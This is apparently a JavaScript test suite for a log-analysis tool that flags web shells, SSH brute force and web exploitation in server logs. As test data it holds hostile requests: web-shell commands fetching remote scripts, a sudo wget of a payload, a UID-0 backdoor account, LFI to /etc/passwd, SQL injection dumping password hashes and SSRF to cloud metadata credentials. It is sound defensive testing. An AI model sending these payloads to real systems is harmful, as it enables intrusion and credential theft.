import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

/**
 * Prova de execucao do web shell e vizinhos: robo mandando ?cmd=id para a home (mesma pagina, mesmo
 * tamanho), leitores de um blog de tecnologia abrindo /tutorial.php?cmd=wget,
 * IPv4 mapeado em IPv6 no sshd, web shell com parametro de nome qualquer, um
 * escritorio inteiro atras do mesmo IP errando a senha, e exploracao com
 * resposta fora do normal. Cada teste trava uma correcao.
 */
const an = await import('../src/pipeline/analysis.js');
const { normalizeEvent, strictCommand } = await import('../src/security/normalize.js');
const { buildRuleReport } = await import('../src/report/deterministic.js');
const { EXAMPLES } = await import('../../frontend/src/components/landing/examples.js');

async function run(name, lines) {
  const dir = await mkdtemp(join(tmpdir(), 'sentinela-teste-'));
  const p = join(dir, name);
  await writeFile(p, lines.join('\n'));
  const a = an.create({ name, origin: 'upload' });
  await an.addServerFile(a, p, { owned: false });
  await an.run(a);
  assert.equal(a.status, 'ready', a.error);
  const o = an.overview(a);
  const report = buildRuleReport(a.context).markdown;
  await an.remove(a.id);
  await rm(dir, { recursive: true, force: true });
  return { o, report };
}
const analyze = async (name, lines) => (await run(name, lines)).o;

const norm = (line) => normalizeEvent({ line, message: line, level: null, multiline: false, raw_ref: { file: 'x', line_no: 1 } });
// syslog: o parser entrega a mensagem sem o horario
const normSys = (line) => normalizeEvent({ line, message: line.replace(/^\w{3}\s+\d+\s+[\d:]+\s+/, ''), level: null, multiline: false, raw_ref: { file: 'x', line_no: 1 } });
const alert = (o, id) => o.alerts.find((x) => x.rule_id === id);
const actor = (o, ip) => o.actors.find((x) => x.ip === ip);
const invaders = (o) => o.actors.filter((x) => x.role === 'invasor').map((x) => x.ip);

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36';
const W = (ip, t, req, st, bytes, ua = UA) => `${ip} - - [28/Nov/2026:${t} +0000] "${req} HTTP/1.1" ${st} ${bytes} "-" "${ua}"`;
const hhmmss = (s) => `${String(9 + Math.floor(s / 3600)).padStart(2, '0')}:${String(Math.floor((s % 3600) / 60)).padStart(2, '0')}:${String(s % 60).padStart(2, '0')}`;
// 40 visitas a /index.php, todas com o mesmo tamanho (ou com tamanho que varia pouco)
const home = (size) => Array.from({ length: 40 }, (_, i) => W(`198.51.100.${21 + i}`, hhmmss(i * 37), 'GET /index.php', 200, size(i)));

// ─────────────── 1. web shell so com prova de que o comando rodou ───────────────

test('robo manda ?cmd=id para a home e recebe a home (mesmo tamanho): tentativa, nunca invasor', async () => {
  const lines = [...home(() => 15360), W('203.0.113.200', '09:30:00', 'GET /index.php?cmd=id', 200, 15360, 'Mozilla/5.0 zgrab/0.x'), W('203.0.113.200', '09:30:01', 'GET /index.php?cmd=cat+/etc/passwd', 200, 15360, 'Mozilla/5.0 zgrab/0.x')];
  const { o, report } = await run('access.log', lines);
  const al = alert(o, 'web-shell');
  assert.equal(al.severity, 'media');
  assert.equal(al.unproven, 'sem_prova_de_execucao');
  assert.equal(al.access_proof, null);
  assert.match(al.reason, /sem prova de que algum rodou: a resposta tem o tamanho de \/index\.php sem o comando \(15\.360 bytes\)/);
  assert.equal(o.cases.length, 0);
  assert.equal(o.assessment.verdict, 'tentativa_sem_sucesso');
  assert.match(o.assessment.why.join(' '), /1 IP mandou comando de web shell pela URL, sem prova de que rodou/);
  assert.match(report, /Veredito: tentativa sem sucesso/);
  assert.doesNotMatch(report, /0 IP\(s\) atacaram|n\/d/);
  assert.deepEqual(invaders(o), []);
  assert.match(report, /tentativa de web shell, sem prova de execução/);
  assert.doesNotMatch(report, /obtiveram acesso|obteve acesso/);

  // a pagina dinamica (15.341 a 15.380 bytes): 15.371 cabe na faixa, tambem sem prova
  const dyn = await analyze('access.log', [...home((i) => 15341 + i), W('203.0.113.200', '09:30:00', 'GET /index.php?cmd=id', 200, 15371, 'Mozilla/5.0 zgrab/0.x')]);
  assert.equal(alert(dyn, 'web-shell').severity, 'media');
  assert.match(alert(dyn, 'web-shell').reason, /cabe na faixa de \/index\.php sem o comando/);
  assert.deepEqual(invaders(dyn), []);

  // o mesmo pedido com a SAIDA do comando (54 bytes no lugar da home): web shell de verdade
  const real = await analyze('access.log', [...home(() => 15360), W('203.0.113.200', '09:30:00', 'GET /index.php?cmd=id', 200, 54, 'curl/8.5.0')]);
  assert.equal(alert(real, 'web-shell').severity, 'critica');
  assert.equal(real.assessment.verdict, 'incidente_confirmado');
  assert.deepEqual(invaders(real), ['203.0.113.200']);
});

test('seis leitores de um blog abrem /tutorial.php?cmd=wget (mesma pagina, mesmo tamanho): ninguem "obteve acesso"', async () => {
  const lines = [];
  for (let i = 0; i < 6; i++) {
    const ip = `198.51.100.${11 + i}`;
    lines.push(W(ip, `10:0${i + 1}:09`, 'GET /artigos/linux.php?exemplo=cat+/etc/passwd', 200, 22411));
    lines.push(W(ip, `10:0${i + 1}:15`, 'GET /tutorial.php?cmd=wget+http://198.51.100.200/arquivo.tar.gz&passo=2', 200, 15003, 'Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0'));
  }
  const { o, report } = await run('access.log', lines);
  assert.equal(o.cases.length, 0);
  assert.deepEqual(invaders(o), []);
  assert.equal(o.assessment.verdict, 'tentativa_sem_sucesso');
  assert.ok(o.alerts.filter((x) => x.rule_id === 'web-shell').every((x) => x.severity === 'media' && x.unproven));
  assert.match(alert(o, 'web-shell').reason, /todas as respostas têm o mesmo tamanho \(15\.003 bytes\)/);
  assert.doesNotMatch(report, /IPs obtiveram acesso/);
});

test('web shell provado por envio, por respostas diferentes ou pela pagina sem o comando', async () => {
  // script na pasta de uploads com o envio no log antes (de qualquer IP): um comando so ja basta
  const up = await analyze('access.log', [W('198.51.100.70', '10:59:00', 'POST /perfil/foto', 200, 90), W('203.0.113.70', '11:00:00', 'GET /uploads/fotos/a.php?cmd=id', 200, 0, 'curl/8.5.0')]);
  assert.equal(alert(up, 'web-shell').severity, 'critica');
  assert.deepEqual(invaders(up), ['203.0.113.70']);
  // a pasta sozinha, sem envio nenhum no log: o robo pede /uploads/shell.php em todo site
  const bare = await analyze('access.log', [W('203.0.113.70', '11:00:00', 'GET /uploads/fotos/a.php?cmd=id', 200, 0, 'curl/8.5.0')]);
  assert.equal(alert(bare, 'web-shell').severity, 'media');
  assert.deepEqual(invaders(bare), []);

  // arquivo enviado por formulario e, depois, um script novo respondendo comando
  const form = await analyze('access.log', [W('203.0.113.71', '11:00:00', 'POST /perfil/avatar', 200, 90), W('203.0.113.71', '11:01:00', 'GET /img/a.php?cmd=id', 200, 54, 'curl/8.5.0')]);
  assert.equal(alert(form, 'web-shell').severity, 'critica');

  // sem referencia e sem envio: dois comandos com respostas bem diferentes
  const two = await analyze('access.log', [W('203.0.113.72', '11:00:00', 'GET /x.php?cmd=id', 200, 54, 'curl/8.5.0'), W('203.0.113.72', '11:00:10', 'GET /x.php?cmd=cat+/etc/passwd', 200, 1877, 'curl/8.5.0')]);
  assert.equal(alert(two, 'web-shell').severity, 'critica');

  // um comando so, sem referencia, sem envio: tentativa
  const one = await analyze('access.log', [W('203.0.113.73', '11:00:00', 'GET /x.php?cmd=id', 200, 54, 'curl/8.5.0')]);
  assert.equal(alert(one, 'web-shell').severity, 'media');
  assert.deepEqual(invaders(one), []);

  // os exemplos que tem de continuar confirmados: o do "teste aqui" (colado.log)
  const ex = EXAMPLES.find((x) => x.id === 'webshell').text.split('\n');
  const { o: pg, report } = await run('colado.log', ex);
  assert.equal(pg.assessment.verdict, 'incidente_confirmado');
  assert.equal(alert(pg, 'web-shell').severity, 'critica');
  assert.match(report, /o script foi enviado ao site e executado a partir de IP externo, e o que ele rodou \(reconhecimento, leitura de senhas, download, sudo\)/);
});

test('comando em parametro de nome qualquer num .php de plugin, tema ou upload', async () => {
  const P = '/wp-content/plugins/hello-dolly/hello.php';
  const cmds = [['uname+-a', 2534], ['id', 140], ['cat+/var/www/html/config.php', 2870], ['ls+-la+/home', 396], ['wget+-qO-+http://198.51.100.9/x.sh', 2091]];
  const lines = cmds.map(([c, b], i) => W('203.0.113.91', `12:0${i}:00`, `GET ${P}?z=${c}`, 200, b, 'Mozilla/5.0'));
  const { o, report } = await run('access.log', lines);
  assert.ok(o.alerts.some((x) => x.rule_id === 'web-shell'), o.alerts.map((x) => x.rule_id).join(','));
  // respostas bem diferentes para cada comando: rodou
  assert.equal(alert(o, 'web-shell').severity, 'critica');
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.deepEqual(invaders(o), ['203.0.113.91']);
  // sem envio no lote: o relatorio nao diz que o script "foi enviado"
  assert.doesNotMatch(report, /o script foi enviado/);
  assert.match(report, /o script respondeu a comandos a partir de IP externo/);
  assert.match(report, /procurar outros scripts em wp-content\/plugins e themes/);

  // as mesmas URLs, todas com o mesmo tamanho: alerta de tentativa, sem prova
  const same = await analyze('access.log', cmds.map(([c], i) => W('203.0.113.91', `12:0${i}:00`, `GET ${P}?z=${c}`, 200, 2534, 'Mozilla/5.0')));
  assert.equal(alert(same, 'web-shell').severity, 'media');
  assert.deepEqual(invaders(same), []);

  // o parametro de nome qualquer exige comando sem ambiguidade
  assert.equal(norm(W('198.51.100.5', '12:00:00', `GET ${P}?z=id`, 200, 140)).event_type, 'web.webshell');
  for (const q of ['orderby=id&order=asc', 'q=find+red+shoes', 'ver=6.4.2', 'action=list&id=5']) {
    assert.notEqual(norm(W('198.51.100.5', '12:00:00', `GET ${P}?${q}`, 200, 140)).event_type, 'web.webshell', q);
  }
  // fora de plugin, tema e upload, nome qualquer nao conta (so os classicos cmd, exec...)
  assert.notEqual(norm(W('198.51.100.5', '12:00:00', 'GET /artigos/linux.php?exemplo=cat+/etc/passwd', 200, 22411)).event_type, 'web.webshell');
  assert.equal(strictCommand('find red shoes', { alone: true }), false);
  assert.equal(strictCommand('ls -la /home', { alone: false }), true);
});

// ─────────────────────── 2. IPv4 mapeado em IPv6 no sshd ───────────────────────

test('sshd com "::ffff:203.0.113.44" e o mesmo IPv4 (forca bruta, acesso e IP no caso)', async () => {
  const lines = [];
  for (let i = 0; i < 20; i++) lines.push(`Nov 28 06:00:${String(10 + i).padStart(2, '0')} web01 sshd[${110 + i}]: Failed password for deploy from ::ffff:203.0.113.44 port ${40010 + i} ssh2`);
  lines.push('Nov 28 06:00:30 web01 sshd[199]: Accepted password for deploy from ::ffff:203.0.113.44 port 49999 ssh2');
  lines.push('Nov 28 06:01:00 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 sysupd');
  const o = await analyze('auth.log', lines);
  assert.equal(alert(o, 'ssh-forca-bruta-com-acesso').severity, 'critica');
  assert.ok(o.cases[0].entities.ips.includes('203.0.113.44'), o.cases[0].entities.ips.join(','));
  assert.equal(actor(o, '203.0.113.44').role, 'invasor');
  assert.ok(!o.actors.some((a) => a.ip.startsWith('::ffff:')));
  // metade v4, metade mapeado: uma rajada so, do mesmo IP
  const half = lines.map((l, i) => (i < 10 ? l.replace('::ffff:', '') : l));
  assert.equal(actor(await analyze('auth.log', half), '203.0.113.44').ssh.failed, 20);
  // PAM e sshd(pam_unix) antigo: rhost mapeado tambem
  const pam = normSys('Nov 28 06:00:10 web01 sshd[110]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=::ffff:203.0.113.44  user=deploy');
  assert.equal(pam.src_ip, '203.0.113.44');
  const legacy = normSys('Jun 14 15:16:01 combo sshd(pam_unix)[19939]: authentication failure; logname= uid=0 euid=0 tty=NODEVssh ruser= rhost=::ffff:218.188.2.4');
  assert.equal(legacy.src_ip, '218.188.2.4');
  // IPv6 de verdade continua IPv6
  assert.equal(normSys('Nov 28 06:00:10 web01 sshd[110]: Failed password for deploy from 2001:db8::7 port 4001 ssh2').src_ip, '2001:db8::7');
});

// ─────────────────────── 4. escritorio atras do mesmo IP ───────────────────────

const OFFICE = [
  'Nov 28 09:01:19 web01 sshd[2001]: Failed password for carla from 198.51.100.30 port 48640 ssh2',
  'Nov 28 09:01:24 web01 sshd[2002]: Failed password for ana from 198.51.100.30 port 41076 ssh2',
  'Nov 28 09:01:30 web01 sshd[2003]: Failed password for bruno from 198.51.100.30 port 41045 ssh2',
  'Nov 28 09:02:34 web01 sshd[2004]: Failed password for bruno from 198.51.100.30 port 42059 ssh2',
  'Nov 28 09:02:44 web01 sshd[2005]: Failed password for carla from 198.51.100.30 port 42161 ssh2',
  'Nov 28 09:02:48 web01 sshd[2006]: Failed password for ana from 198.51.100.30 port 41345 ssh2',
  'Nov 28 09:03:10 web01 sshd[2007]: Failed password for carla from 198.51.100.30 port 41748 ssh2',
  'Nov 28 09:03:21 web01 sshd[2008]: Failed password for ana from 198.51.100.30 port 46286 ssh2',
  'Nov 28 09:03:30 web01 sshd[2009]: Failed password for bruno from 198.51.100.30 port 48189 ssh2',
  'Nov 28 09:04:38 web01 sshd[2010]: Accepted password for bruno from 198.51.100.30 port 43165 ssh2',
  'Nov 28 09:04:48 web01 sshd[2011]: Accepted password for ana from 198.51.100.30 port 42868 ssh2',
  'Nov 28 09:04:59 web01 sshd[2012]: Accepted password for carla from 198.51.100.30 port 41316 ssh2',
];

test('tres pessoas no mesmo IP de escritorio erram a propria senha 3 vezes e entram: suspeita, nao invasao', async () => {
  const { o, report } = await run('auth.log', OFFICE);
  assert.equal(o.assessment.verdict, 'atividade_suspeita');
  assert.equal(o.cases.length, 0);
  const al = alert(o, 'ssh-forca-bruta-com-acesso');
  assert.equal(al.severity, 'media');
  assert.equal(al.capped, 'mesmo_ip_varias_pessoas');
  assert.equal(al.access_proof, 'suspeita');
  assert.match(al.reason, /3 contas erraram poucas vezes cada \(no máximo 3\).*escritório, NAT/);
  assert.equal(actor(o, '198.51.100.30').role, 'suspeito');
  assert.match(o.assessment.why.join(' '), /entrou em 3 contas .*escritório atrás do mesmo IP/);
  assert.match(report, /provável escritório atrás do mesmo IP/);
});

test('o mesmo IP vira invasao com conta que errou e nao entrou, muitas falhas por conta ou pos-invasao', async () => {
  // uma quarta conta tentada que nunca entrou: lista de robo
  const extra = [...OFFICE.slice(0, 9), 'Nov 28 09:03:40 web01 sshd[2020]: Failed password for admin from 198.51.100.30 port 40001 ssh2', ...OFFICE.slice(9)];
  const a = await analyze('auth.log', extra);
  assert.equal(alert(a, 'ssh-forca-bruta-com-acesso').severity, 'critica');
  assert.equal(actor(a, '198.51.100.30').role, 'invasor');

  // seis falhas numa conta: mais que "poucas"
  const many = [...OFFICE.slice(0, 9)];
  for (let i = 0; i < 3; i++) many.push(`Nov 28 09:03:${String(40 + i * 6).padStart(2, '0')} web01 sshd[${2030 + i}]: Failed password for ana from 198.51.100.30 port ${40100 + i} ssh2`);
  many.push(...OFFICE.slice(9));
  assert.equal(alert(await analyze('auth.log', many), 'ssh-forca-bruta-com-acesso').severity, 'critica');

  // pos-invasao na sessao de uma das contas (nao a do alerta): confirma
  const post = [...OFFICE, 'Nov 28 09:06:00 web01 sudo:    carla : TTY=pts/2 ; PWD=/home/carla ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.9/x -O /tmp/.x'];
  const d = await analyze('auth.log', post);
  assert.equal(alert(d, 'ssh-forca-bruta-com-acesso').severity, 'critica');
  assert.equal(d.assessment.verdict, 'incidente_confirmado');
});

// ─────────────── 5. exploracao respondida com resposta fora do normal ───────────────

test('LFI lendo arquivos diferentes, UNION com megabytes e SSRF ao metadado da nuvem com 200 sobem para critico', async () => {
  const ua = 'python-requests/2.31';
  const lfi = await analyze('access.log', [W('203.0.113.90', '11:00:00', 'GET /download.php?arquivo=../../../../etc/passwd', 200, 2381, ua), W('203.0.113.90', '11:00:05', 'GET /download.php?arquivo=../../../../var/www/html/.env', 200, 1290, ua)]);
  const l = alert(lfi, 'web-exploracao-com-sucesso');
  assert.equal(l.severity, 'critica');
  assert.match(l.reason, /devolveu tamanhos bem diferentes para cada arquivo pedido/);
  assert.equal(lfi.assessment.verdict, 'incidente_confirmado');

  const sqli = await analyze('access.log', [W('203.0.113.90', '11:01:00', 'GET /produto.php?id=-1%27%20UNION%20SELECT%20login,senha_hash,email%20FROM%20clientes--%20-', 200, 4812331, 'sqlmap/1.8')]);
  assert.equal(alert(sqli, 'web-exploracao-com-sucesso').severity, 'critica');
  assert.match(alert(sqli, 'web-exploracao-com-sucesso').reason, /4,6 MB: os dados saíram na resposta/);

  const ssrf = norm(W('203.0.113.90', '11:02:00', 'GET /preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role', 200, 1308, 'curl/8.5'));
  assert.ok(ssrf.attack.includes('ssrf_metadata'));
  const s = await analyze('access.log', [W('203.0.113.90', '11:02:00', 'GET /preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role', 200, 1308, 'curl/8.5')]);
  assert.equal(alert(s, 'web-exploracao-com-sucesso').severity, 'critica');

  // sem resposta anormal: continua alta (o 200 sozinho nao prova)
  const page = [];
  for (let i = 0; i < 5; i++) page.push(W(`198.51.100.${40 + i}`, `10:0${i}:00`, `GET /produto.php?id=${i + 1}`, 200, 9100 + i * 37));
  const normal = await analyze('access.log', [...page, W('203.0.113.90', '11:01:00', 'GET /produto.php?id=1%27%20UNION%20SELECT%201,2,3--', 200, 9120, 'sqlmap/1.8'), W('203.0.113.90', '11:00:00', 'GET /download.php?arquivo=../../../../etc/passwd', 200, 2381, ua), W('203.0.113.90', '11:00:05', 'GET /download.php?arquivo=../../../../etc/shadow', 200, 2390, ua)]);
  assert.equal(alert(normal, 'web-exploracao-com-sucesso').severity, 'alta');
  // metadado num parametro respondido com 403: nao e exploracao com sucesso
  assert.ok(!(await analyze('access.log', [W('203.0.113.90', '11:02:00', 'GET /preview?url=http://169.254.169.254/latest/', 403, 120, 'curl/8.5')])).alerts.some((x) => x.rule_id === 'web-exploracao-com-sucesso'));
});

// ──────────────────────────── 8. syslog RFC 5424 ────────────────────────────

test('syslog RFC 5424 ("<38>1 2026-...Z web01 sshd 7010 - - ...") segue o caminho do syslog classico', async () => {
  const lines = [];
  for (let i = 0; i < 10; i++) lines.push(`<38>1 2026-11-28T15:00:${String(10 + i).padStart(2, '0')}.000Z web01 sshd ${7010 + i} - - Failed password for deploy from 203.0.113.42 port ${50010 + i} ssh2`);
  lines.push('<38>1 2026-11-28T15:00:40.000Z web01 sshd 7100 - - Accepted password for deploy from 203.0.113.42 port 59999 ssh2');
  lines.push('<86>1 2026-11-28T15:01:00.000Z web01 sudo - - [meta sequenceId="7"]   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 sysupd');
  const o = await analyze('syslog.log', lines);
  assert.ok(!o.assessment.unrecognized, 'formato reconhecido');
  assert.equal(alert(o, 'ssh-forca-bruta-com-acesso').severity, 'critica');
  assert.ok(o.alerts.some((x) => x.rule_id === 'conta-uid0'));
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(actor(o, '203.0.113.42').ssh.failed, 10);
});
